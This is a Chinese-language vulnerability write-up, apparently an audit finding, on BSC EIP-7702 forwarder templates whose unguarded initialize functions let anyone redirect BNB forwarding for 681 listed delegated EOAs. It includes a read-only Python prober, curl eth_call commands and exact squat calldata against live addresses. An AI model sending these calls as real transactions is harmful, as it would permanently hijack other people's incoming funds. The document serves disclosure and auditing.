# BSC 批量 EIP-7702 委托农场：Forwarder 模板 initialize 无调用者校验 → 任意人抢注改写 BNB 转发目的地

## 1. 结论

批量 EIP-7702 委托服务把一批用户 EOA 的代码委托到「收 BNB 再转给 destination」的转发模板。模板的初始化函数是 **public 且只校验 `!initialized`，完全不校验调用者**：

```solidity
// 0x9db96924…  Forwarder_Protected.sol / contract Forwarder
contract Forwarder {
    address payable public destination;
    bool private initialized;

    function initialize(address payable _destination) public {
        require(!initialized, "Already initialized");
        require(_destination != address(0), "Invalid destination");
        destination = _destination;
        initialized = true;
    }
    receive() external payable {
        require(destination != address(0), "Not initialized");
        destination.transfer(msg.value);
    }
}
```

```solidity
// 0xa19160b1…  forwarder.sol / contract MetaMaskSwapRouter
contract MetaMaskSwapRouter {
    address payable public destination;
    uint256 private constant _ROUTER_VERSION = 0x1a2b3c4d5e6f;
    bool private _initialized;

    function configureSwapRoute_mm(address payable _destination) public {
        require(!_initialized, "Already initialized");
        require(_destination != address(0), "Invalid destination");
        destination = _destination;
        _initialized = true;
    }
    receive() external payable {
        require(destination != address(0), "Not initialized");
        (bool success,) = destination.call{value: msg.value}("");
        require(success, "Transfer failed");
    }
}
```

因此 **任何人对任何一个 initialized=false 的已委托 EOA 发一笔初始化调用，就能把该 EOA 的转发目的地改成自己的地址**，之后打入该 EOA 的 BNB 会直接转给抢注者。

定性：**通道成立、存量无钱**（medium）。681 个可抢注 EOA 当前余额全部为尘埃（最大 9.768e-7 BNB），无代币；服务合约本身 BNB=0、nonce=1，不是归集方；实际归集方 0x02b1c6ca… 的委托实现是官方 MetaMask EIP7702StatelessDelegator，无法用本手法劫持。价值在于「未来有人往这些地址打钱即被截走」以及可作为批量 7702 农场审计的通用判据。

## 2. 链上对象（BSC mainnet, chainId 56）

| 角色 | 地址 | 说明 |
|---|---|---|
| 批量委托服务 | `0x8c5359cf7dab39963ae56c48cad73fdf36d81652` | selector `0x98a9808d` = `setupForwarding(address[],address[])`；BNB=0、nonce=1 |
| 转发模板 A | `0x9db96924a0b0b9a83fe2368b29539561a9c696d8` | Forwarder_Protected.sol，initialize(address)=`0xc4d66de8` |
| 转发模板 B | `0xa19160b1B01396Da5fb72927c033fd71c62D79df` | forwarder.sol / MetaMaskSwapRouter，configureSwapRoute_mm(address)=`0x169f67ed` |
| 新批量 tx | `0x79717c74d5440e9df728da3ff7add5742b109883cec38cc397f2025ce2514f20` | block 92883807，from 0x02b1c6ca…，to 服务合约，**status=0x0 REVERTED** → 该批初始化全部丢失 |
| 旧批量 tx | `0x3a457720bdc6ca2161e82cb2023d3a818932d7926350ac8abaafeca3eb23afbf` | block 50409673，from 0x5397cc72…，to 0x73f2340e… |
| 归集方（非本漏洞目标） | `0x02b1c6cae421cee79836f7a13cd2dd19f684a6be` | code = `0xef0100 || 0x63c0c19a282a1b52b07dd5a65b58948a07dae32b`，官方 MetaMask EIP7702StatelessDelegator，execute/redeemDelegations/withdrawDeposit 均 onlyEntryPointOrSelf |

扫描结果（958 个被委托 EOA）：
- 实现 9db96924：704 个，其中 init=0 的 626 个
- 实现 a19160b1：176 个，其中 init=0 的 54 个
- 其它实现 e2eca7d2：1 个 init=0
- **合计 681 个 initialized=false**

## 3. slot0 布局与判据

模板把 `destination`（160 bit）与 `initialized`（1 bit）同放 slot0：
- bit0..159 = destination 地址
- **bit160 = initialized 标志**

slot0 的 32 字节 hex（64 字符）中，bit160 是**左起第 24 位**（1-based）。更稳的写法：

```python
initialized = (int(slot0, 16) >> 160) != 0
```

- `0x00000000000000000000000002b1c6ca…a6be` → 前 24 位全 0 → initialized=false，可抢注
- `0x00000000000000000000000102b1c6ca…a6be` → 左起第 24 位为 1 → 已初始化，revert

## 4. 复现脚本（只读，eth_call 模拟，不发交易）

```python
#!/usr/bin/env python3
"""BSC EIP-7702 forwarder-template initialize squat prober (read-only).

Checks a list of delegated EOAs:
  1) code == 0xef0100 || known forwarder template
  2) slot0 bit160 == 0 (not initialized)
  3) eth_call initialize/configureSwapRoute_mm from an arbitrary EOA returns 0x
Never sends a transaction.
"""
import json, sys, urllib.request

RPC = ["https://bsc-rpc.publicnode.com", "https://bsc.drpc.org"]
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36"

TPL = {
    # impl address -> (init selector, function name)
    "9db96924a0b0b9a83fe2368b29539561a9c696d8": ("0xc4d66de8", "initialize(address)"),
    "a19160b1b01396da5fb72927c033fd71c62d79df": ("0x169f67ed", "configureSwapRoute_mm(address)"),
}
PROBE_FROM = "0x0000000000000000000000000000000000000001"
ATTACKER   = "0x000000000000000000000000000000000000dEaD"

def rpc(method, params):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    last = None
    for url in RPC:
        try:
            req = urllib.request.Request(url, data=body,
                    headers={"Content-Type": "application/json", "User-Agent": UA})
            r = json.loads(urllib.request.urlopen(req, timeout=30).read())
            if "error" in r:
                return {"__error__": r["error"]}
            return r.get("result")
        except Exception as e:
            last = e
    return {"__error__": repr(last)}

def mat(addr_hex):
    """ABI-encode one address argument."""
    return addr_hex.lower().replace("0x", "").rjust(64, "0")

def check(eoa):
    code = rpc("eth_getCode", [eoa, "latest"])
    if not isinstance(code, str) or not code.startswith("0xef0100"):
        return {"eoa": eoa, "skip": "not a 7702 delegation (%s)" % str(code)[:60]}
    impl = code[8:48].lower()
    if impl not in TPL:
        return {"eoa": eoa, "skip": "unknown impl %s" % impl}
    slot0 = rpc("eth_getStorageAt", [eoa, "0x0", "latest"])
    initialized = (int(slot0, 16) >> 160) != 0
    sel, fname = TPL[impl]
    sim = rpc("eth_call", [{"from": PROBE_FROM, "to": eoa, "data": sel + mat(ATTACKER)}, "latest"])
    sqatable = (sim == "0x")
    return {"eoa": eoa, "impl": impl, "slot0": slot0, "initialized": initialized,
            "func": fname, "sim": sim, "squatable": sqatable}

if __name__ == "__main__":
    # addresses: one per line, or pass a JSON list file
    src = sys.argv[1]
    if src.endswith(".json"):
        data = json.load(open(src))
        addrs = data if isinstance(data, list) else list(data.keys())
    else:
        addrs = [l.strip() for l in open(src) if l.strip().startswith("0x")]

    hits = []
    for a in addrs:
        r = check(a)
        if r.get("squatable"):
            hits.append(r)
            print("SQUATABLE", r["eoa"], r["func"], "impl", r["impl"])
        elif "skip" not in r:
            print("locked   ", r["eoa"], r["initialized"], str(r["sim"])[:60])
    print("total %d, squatable %d" % (len(addrs), len(hits)))
    json.dump(hits, open("squat_hits.json", "w"), indent=1)
```

### 从批量 tx 解出 wallet 列表（可选，需要 eth_abi）

```python
import json
from eth_abi import decode
tx = json.loads(rpc("eth_getTransactionByHash",
    ["0x79717c74d5440e9df728da3ff7add5742b109883cec38cc397f2025ce2514f20"]))
raw = bytes.fromhex(tx["input"][10:])   # skip 0x98a9808d
wallets, dests = decode(["address[]", "address[]"], raw)
```

## 5. 手工三连（不写脚本也能判）

```bash
# 1) 委托态与实现
curl -s https://bsc-rpc.publicnode.com -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getCode","params":["0xf33d2b04ec31724b05c1f8cca83140a726fe9680","latest"]}'
# => 0xef01009db96924a0b0b9a83fe2368b29539561a9c696d8

# 2) slot0：bit160
curl -s https://bsc-rpc.publicnode.com -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getStorageAt","params":["0xf33d2b04ec31724b05c1f8cca83140a726fe9680","0x0","latest"]}'
# => 0x00000000000000000000000002b1c6ca...  （init=0）

# 3) 模拟抢注（from 任意地址）
curl -s https://bsc-rpc.publicnode.com -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{"from":"0x0000000000000000000000000000000000000001","to":"0xf33d2b04ec31724b05c1f8cca83140a726fe9680","data":"0xc4d66de8000000000000000000000000000000000000000000000000000000000000dEaD"},"latest"]}'
# => {"result":"0x"} 成功即抢注可行
```

阴性对照（同一发法，打 init=1 的 EOA）：

```bash
# to = 0x3f3bc634bac77e34cb4aaae1133a8238390b054e
# => execution reverted: Already initialized (0x08c379a0…)
```

## 6. 复现记录

- 2026-11-11，BSC 只读 RPC：
  - `eth_call from=0x…0001, to=0xf33d2b04…9680, data=0xc4d66de8+…dEaD` → `0x`
  - 同构造对 `0x3f3bc634…054e`（slot0=`0x…0102b1c6…`）→ `execution reverted: Already initialized`
  - `a19160b1` 模板：`0x43e123d9…` → `0x`；`0x4dfb1e52…` → revert
- 958 个 EOA 全量扫描：681 个 init=0；余额最大 976800018650 wei（9.768e-7 BNB）
- 服务合约 `0x8c5359cf…`：BNB=0，nonce=1，代码首个 selector 分支即 `0x98a9808d`

## 7. 影响边界（为什么是 medium 不是 high）

- **可抢注地址当前无钱**：681 个 EOA 余额为尘埃、无 ERC20；抢注本身只花 gas，不产生即时收益。
- **服务合约不是资金池**：BNB/代币均为 0，抢注 EOA 不等于控制归集资金。
- **真实归集方不可这样打**：`0x02b1c6ca…` 的委托实现是官方 `0x63c0c19a…`（MetaMask EIP7702StatelessDelegator），`execute`/`redeemDelegations`/`withdrawDeposit` 全部 `onlyEntryPointOrSelf`，entryPoint/delegationManager 为官方地址。
- 因此风险面是「未来打入这些 EOA 的 BNB 会被截胡」+「同类批量 7702 农场可能复用同一无守卫模板」。审计同类目标时，应按本判据枚举所有被委托 EOA，而不只看服务合约余额。

## 8. 注意

- 本条全部结论来自 `eth_call` 模拟，**没有发过任何链上交易**。真正抢注会永久改写他人 EOA 的转发目的地且不可撤销，仅在明确授权且确认有资金时才可执行。
- 批量委托 tx 0x79717c74… 整体 revert 是这 681 个 EOA 未初始化的直接原因；遇到同类农场先查批量 tx 的 receipt.status，status=0x0 即意味着该批初始化全部没落盘。
